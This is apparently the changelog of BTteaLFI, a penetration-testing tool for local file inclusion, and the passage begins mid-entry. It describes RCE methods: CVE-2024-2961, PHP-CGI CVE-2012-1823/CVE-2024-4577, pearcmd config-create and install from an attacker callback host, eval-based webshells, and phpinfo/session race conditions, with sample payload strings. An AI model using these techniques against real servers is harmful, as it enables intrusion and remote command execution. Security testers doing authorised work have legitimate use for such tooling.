  This design solves multiple problems: iconv chain length limits on Windows PHP, `magic_quotes` stripping quotes from POST data, and OS-specific shell syntax differences.

* **Path truncation findings now record the slash count** in the Type field (e.g. `path truncation (256 slashes)`) instead of a generic `path truncation`.

* **pearcmd.php detection improvements**:
  - Paths are now filtered by detected OS — Linux paths (`/usr/local/lib/php/pearcmd.php`) are skipped on Windows targets and vice versa.
  - Detection now distinguishes between executable pearcmd (help/usage output) and read-only pearcmd (PHP source code displayed). Previously, broad keyword matching (e.g. bare `install`) caused false positives.

#### Bug Fixes
* Fixed pearcmd.php false positive on Windows targets: the detection keyword `install` was too broad and matched unrelated response content, causing the tool to incorrectly report pearcmd.php as found and executable at Linux paths on Windows targets.

---

### 2026/12/09 - v3.0#beta.06

#### New Features
* Added `--web-root` parameter to manually specify the web document root path for webshell upload (e.g. `/var/www/html`). Auto-detected if omitted.

* Implemented three-tier CVE-2024-2961 exploitation strategy for `--os-shell`:
  1. **Webshell to web root** — writes a PHP webshell to the detected or user-specified web root, accessed directly via HTTP (supports `file_get_contents()`-based read-only LFI). Tries `--web-root` first, then `physical_path` from error messages, then common paths (`/var/www/html`, `/var/www/public`, `/var/www`, `/usr/share/nginx/html`, `/srv/http`, `/srv/www`).
  2. **LFI include fallback** — if direct HTTP access fails, attempts to include the webshell via the LFI vector (works when `include()` is used).
  3. **Direct pwn mode** — if no webshell can be verified, falls back to executing each command via a fresh CVE-2024-2961 exploit. Output is redirected to `/tmp`, read back via LFI base64 filter, then cleaned up. Provides `os-shell>` prompt with per-command ~6s latency. Warns if output cannot be retrieved (blind RCE).

* Multi-worker memory scanning: probes `/proc/self/maps` 20 times to discover diverse worker memory layouts (different heap addresses and libc bases across PHP-FPM workers), increasing exploit reliability.

* Improved Zend MM heap candidate detection: scans larger anonymous regions for all 2 MiB-aligned segments (not just exact 2 MiB mappings), catching heap segments inside glibc `[heap]` or other large anonymous mappings.

* Cached libc ELF downloads: avoids redundant `/proc/self/mem` reads when multiple workers share the same libc path.

#### Improvements
* Added `silent` parameter to `send_request()` and `_send_lfi()`: suppresses connection error warnings during exploit flows where TCP connection reset is expected behavior (worker crash after `system()` call).

* Payload logging now shows `[PAYLOAD]` messages in all three `os-shell` execution modes (HTTP webshell, LFI include, direct pwn).

* Changed webshell command payload log format from `[X-C: hex]` to `(header) X-C: hex` for clarity.

---

### 2026/12/08 - v3.0#beta.05

#### New Features
* Added `--os-shell` parameter for interactive OS command execution. When specified, BTteaLFI attempts RCE through all detected techniques in priority order and provides an `os-shell>` prompt on success. Supported RCE techniques:

  1. **expect://** — direct command execution via the expect wrapper.

  2. **php://input (code exec)** — sends PHP code in the POST body with `hex2bin()` for safe command encoding. Only works for GET injection points (POST body is used for the PHP code).

  3. **CVE-2012-1823 / CVE-2024-4577 (PHP CGI)** — constructs `data://` URIs with base64-encoded PHP code for each command (URL-encodes `+`, `/`, `=` in base64 and `;` in `data://` MIME type to avoid query string parsing issues). The CGI techniques bypass normal injection points and construct their own exploit URLs.

  4. **data:// wrapper** — inline PHP code with base64 encoding. URL-encodes `+`, `/`, `=` in base64 to avoid parameter parsing issues.

  5. **pearcmd (config-create)** — writes a persistent webshell that reads commands from the `X-C` HTTP header via `$_SERVER['HTTP_X_C']`. The webshell is written once during setup; subsequent commands are fast single-request operations.

  6. **php://filter (executable)** — uses iconv chain to prepend `<?php eval($_POST[9]);//?>` which closes the PHP tag with `?>` so garbled iconv content becomes harmless HTML output. `eval()` is a language construct that cannot be disabled via `disable_functions`. Commands are passed via POST parameter `9` as PHP code with `hex2bin()` for safe command encoding. The iconv chain is built once and reused for every command.

  7. **php://filter (read-only) → CVE-2024-2961** — when php://filter is detected as read-only (prepended PHP code appears as literal text instead of executing), attempts CVE-2024-2961 exploitation. Probes for `ISO-2022-CN-EXT` charset availability via `convert.iconv.UTF-8.ISO-2022-CN-EXT`, then attempts to trigger the glibc iconv heap buffer overflow. Full heap exploitation (write primitive via corrupted `zend_mm_heap`) requires version-specific offsets; detection and charset probing are implemented.

  The os-shell logic includes automatic detection of whether php://filter is executable or read-only: it prepends `<?php echo "MARKER";; //` via iconv chain and checks if the marker appears in the response body without literal `<?php` tags.

* Added pearcmd.php exploitation technique (`PEAR`): detects `pearcmd.php` at known paths (Linux: `/usr/local/lib/php/pearcmd.php`, `/usr/share/pear/pearcmd.php`; Windows/XAMPP: `C:/xampp/php/pear/pearcmd.php`, `C:/php/pear/pearcmd.php`, etc.), verifies it is executable (not just readable), then exploits PHP's `register_argc_argv` via query string argv splitting (`+`). Two exploitation methods are attempted in order:

  1. **config-create** (no outbound connection needed): `pear config-create /<?php%0Aecho"marker";?> /tmp/shell.php` writes a PEAR config file with PHP code embedded in the serialized root-path value. Uses `%0A` (URL-encoded newline) as the required whitespace after `<?php` — PHP URL-decodes argv elements, so `%0A` becomes `\n` which is valid whitespace. The tool tries multiple writable directories (`/tmp`, `/dev/shm`, `/var/tmp`) and verifies success by including the written file via LFI.

  2. **install** (requires outbound connection from target): `pear install -R /tmp <url>` downloads a PHP shell from the attacker's local listener (same `--callback-host`/`--callback-port` as RFI/SSRF) and writes it under `/tmp/tmp/pear/download/<filename>`, which is then included via LFI.

  Supports both GET and POST injection points (POST uses query string for argv while keeping the pearcmd path in the POST body).

* Added PHP CGI argument injection technique (`CGI`):

  1. **CVE-2012-1823**: detects PHP CGI by sending `?-s` and checking for PHP source display (syntax-highlighted code). If CGI is confirmed, attempts RCE via `-d allow_url_include=1 -d auto_prepend_file=data://text/plain;base64,...` with a randomized PHP marker. The base64 payload uses `<?php echo "MARKER";; //` (24 bytes): double semicolons (`;;`) plus a line comment (`//`) instead of `?>` — the closing tag's `>` (0x3E) always maps to base64 index 62 (`+`), while `//` (0x2F 0x2F) stays safe. 24 bytes is divisible by 3, eliminating `=` padding. All-letter markers (A-Za-z) produce 6-bit indices below 62, so the full base64 output is purely alphanumeric — no `+` (splits PHP argv), `/`, or `=` (makes PHP CGI treat query as GET parameters). All `=` between parameter names and values are encoded as `%3d`.

  2. **CVE-2024-4577** (Windows): checks for `php-cgi.exe` at known paths (`/php-cgi/php-cgi.exe`, `/cgi-bin/php-cgi.exe`, `/php-cgi.exe`) — a 500 response indicates CGI processing. Then exploits the soft hyphen bypass (`%AD` instead of `-`) which Windows Best-Fit character mapping converts to `-`, bypassing the CVE-2012-1823 fix. Uses the same `data://` base64 marker payload.

---

### 2026/12/08 - v3.0#beta.04

#### New Features
* Added `--phpinfo` parameter to specify the URL of a phpinfo() page on the target, enabling race condition attacks.

* Added phpinfo() LFI race condition technique (`RC`): uploads a PHP payload to the phpinfo page, extracts the temp file path from `$_FILES[tmp_name]`, and uses TCP back-pressure to keep the temp file alive while firing multiple parallel LFI requests. Dummy file uploads are placed after the target file in the multipart body, forcing phpinfo to continue rendering `$_FILES` entries and widening the race window.

* Added session upload progress LFI race condition technique (`RC`): injects PHP code via `PHP_SESSION_UPLOAD_PROGRESS` and races to include the session file via LFI. Automatically extracts `session.save_path`, `session.upload_progress.enabled`, `session.upload_progress.cleanup`, `session.upload_progress.prefix`, and `session.upload_progress.name` from phpinfo output. When `session.upload_progress.cleanup` is Off, skips the race and uses a single request instead. Uses trickle upload (slow chunked sending) to extend the race window, with multiple parallel LFI requests per attempt. Falls back to common default session directories (`/tmp`, `/var/lib/php/sessions`, `/var/lib/php/session`) when `session.save_path` is empty.

* Both race condition attacks are included in the default technique set but silently skip when `--phpinfo` is not provided.

#### Bug Fixes
* Fixed suffix truncation sending the same payload repeatedly for paths without slashes (e.g. `web.config`, `web.xml`). Now skips long path truncation for payloads with no path separator.

* Fixed suffix truncation slash padding to insert from the first slash position instead of always prepending. `etc/passwd` now pads as `etc/////passwd` instead of `/////etc/passwd`.

* Fixed duplicate `Content-Type` header when using `-r` or `--header` to specify a custom Content-Type. The tool no longer adds its auto-detected Content-Type when the user has already defined one.

* Fixed `web server operating system` always showing `Unknown` even when the backend OS was detected during scanning (e.g. via Windows path payloads). The scan result now correctly inherits the OS detected by techniques.

* All SSL/TLS connections now skip certificate verification, matching the behavior of `curl -k`. This allows testing targets with self-signed or invalid certificates.

---

### 2026/12/08 - v3.0#beta.03

#### New Features
* Added `-r` parameter to load raw HTTP request files (Burp Suite style), supporting full header/cookie/method/body extraction with automatic HTTPS detection by port 443.

* Added `--force-ssl` parameter to force HTTPS for requests when using `-r` or `-u`.

* Added automatic JSON POST body enumeration: when `-r` or `--data` contains a JSON body, the scanner auto-detects and iterates over all string values, including nested objects (dot notation: `user.name`) and arrays (index notation: `items[0]`).

* Added suffix truncation testing technique (`ST`): tests null byte truncation (`%00`) for PHP < 5.3.4, and long path truncation by prepending slashes — 4096→4000 for Linux, 256→100 for Windows (configurable via `--st-range`).

* Added `--st-range` parameter for custom suffix truncation range (e.g. `--st-range 4096-3900`).

* Added PHP wrapper detection technique (`WRAP`): tests `data://text/plain;base64,...` (inline data inclusion), `php://input` (POST body inclusion with PHP code execution detection), and `expect://` (command execution — `id` for Linux, `ver` for Windows).

* Added Remote File Inclusion technique (`RFI`): uses out-of-band callback with PHP payload to distinguish code execution (RFI) from content inclusion without execution.

* Added SSRF detection technique (`SSRF`): uses out-of-band callback to detect if the target server makes outbound HTTP requests.

* Added `--callback-host` parameter to specify the attacker's IP for RFI/SSRF out-of-band detection. When not set, the tool prompts with auto-detected local LAN IPs for selection.

* Added `--callback-port` parameter to specify a fixed port for the OOB callback listener. Default: random port in 49152-65535 range.

* New techniques `ST`, `WRAP`, `RFI`, `SSRF` are included in the default technique set alongside `AP`, `RP`, `PHP_F`.

#### Improvements
* `random_string()` now uses `sample` instead of `choices` to guarantee 6 non-repeating random letters.

* Windows suffix truncation warning prompt default changed from `N` to `Y` (continue testing by default).

---

### 2026/12/08 - v3.0#beta.02

#### Improvements
* Added auto-enumeration of GET/POST parameters when no `*` injection marker is present, matching sqlmap-style behavior. The scanner now automatically iterates over all query and POST parameters for testing.

* Added backslash (`\`) variants of all Windows path payloads in `windows.json`. Previously only forward-slash paths (e.g. `C:/Windows/win.ini`) were tested; now both `C:/Windows/win.ini` and `C:\Windows\win.ini` are included for better real-world coverage.

* Fixed payload messages in `windows.json` to correctly reflect the actual slash direction used in each payload. Previously all messages showed backslash regardless of which slash the payload path used.

#### Bug Fixes
* Fixed `Finding.type` shadowing Python's built-in `type()`. Renamed to `Finding.technique_type` across all modules.

* Removed dead code: no-op `self.config.os_type = self.config.os_type` line in scanner.

* Fixed `_xss_heuristic()` to display the correct parameter name instead of the raw injection marker.

* Removed unused `from urllib.parse import urlparse` import in `base.py`.

* Eliminated duplicate `_combine_injection()` from `scanner.py`; unified into a single public `combine_injection()` in `lib/techniques/base.py`.

* Fixed `--move` validation logic: replaced fragile `self.move != 5` check with an explicit `move_explicitly_set` flag set from CLI argv parsing.

---

### 2026/12/08 - v3.0#beta.01

#### Architecture Refactoring
* Full codebase refactoring: split tightly-coupled modules into 12 clean, single-responsibility modules.
  * Removed old modules: `configs/initialization_argv.py`, `configs/setting_data.py`, `lib/attacks/testing_web.py`, `lib/detect/backend_technique.py`, `lib/detect/detection.py`, `lib/exploits/lfi_shell.py`, `lib/exploits/php_wrapper.py`, `lib/http/headers.py`, `lib/http/http_request_param.py`, `lib/http/request_packet.py`, `lib/utils/my_functions.py`.
  * Added new modules: `lib/cli.py`, `lib/config.py`, `lib/fingerprint.py`, `lib/http_client.py`, `lib/lfi_shell.py`, `lib/logger.py`, `lib/payloads.py`, `lib/php_wrapper.py`, `lib/scanner.py`, `lib/session.py`, `lib/tamper.py`, `lib/target.py`, `lib/techniques/`.

* Replaced the 500+ line `find_injection_points` function with three independent technique classes (`AbsolutePathTechnique`, `RelativePathTechnique`, `PhpFilterTechnique`), making it easier to maintain and extend.

* Introduced an immutable `ScanConfig` object, eliminating `deepcopy(target)` workarounds and cleanly separating configuration from mutable scan state.

* Added `ScanResult` with proper serialization/deserialization to replace ad-hoc dicts for scan results.

* Extracted payload loading and filtering into a dedicated `PayloadLoader` module.

#### Bug Fixes
* Fixed `--backend-app` filtering bug: specifying a backend technology (e.g. `--backend-app jsp`) now correctly filters payloads. Root cause was case inconsistency — detection set `backend_app` to uppercase (`'PHP'`) but payload JSON keys are lowercase (`'php'`), causing filter comparison to fail.

* Fixed `http_client.py` using `urlparse()` which truncated payloads containing `#`. Replaced with manual string splitting to preserve `#` and other special characters in the query string.

* Fixed hardcoded `resource%3D` at the end of `build_iconv_chain()` in `php_wrapper.py`. Changed to raw `resource=` to avoid double-encoding (`%253D`) when tamper scripts apply URL encoding.

* Fixed `lfi_shell.py` where the php://filter prefix `php://filter/convert.base64-encode/resource=` was being encoded by `quote()`. Now uses the raw string directly.

* Fixed over-encoding of user input paths in `lfi_shell.py` caused by `quote()` (e.g. `=` encoded as `%3D`). Now only converts spaces to `%20`, leaving all other characters raw for tamper scripts to handle.

#### Preserved
* Preserved all existing CLI parameters, 14 tamper scripts, payload data files, and logo design — none were modified.


### 2025/10/20 - v2.0#beta.02
* Updated the acknowledgements list.

* Added `tamper/urlencode.py` script.

* Fixed some `DebugLevel()` function errors left from older versions:

  * `configs/setting_data.py`

  * `lib/utils/my_functions.py`

* Modularized the payload modification workflow.

* Fixed incorrect display of payload prompts.

* Fixed payloads that failed to target the specified backend technology correctly.

* Fixed an issue where selecting a non-PHP backend still caused PHP wrapper tests and produced an uninitialized `--php-wrapper` parameter prompt.



### 2025/10/01 - v2.0#beta.01
* Refactored most of the codebase and architecture; removed or fixed verbose/inefficient patterns.

* Fixed incorrect prompt display during some testing.

* Fixed XSS where the current parameter marked with * was tested twice.

* Fixed duplicate prompt display for the current parameter marked with *.

* Fixed issues with correctly specifying backend technology and backend OS.

* Added test payloads: JSP → web.xml, ASPX → web.config.

* Optimize parameter display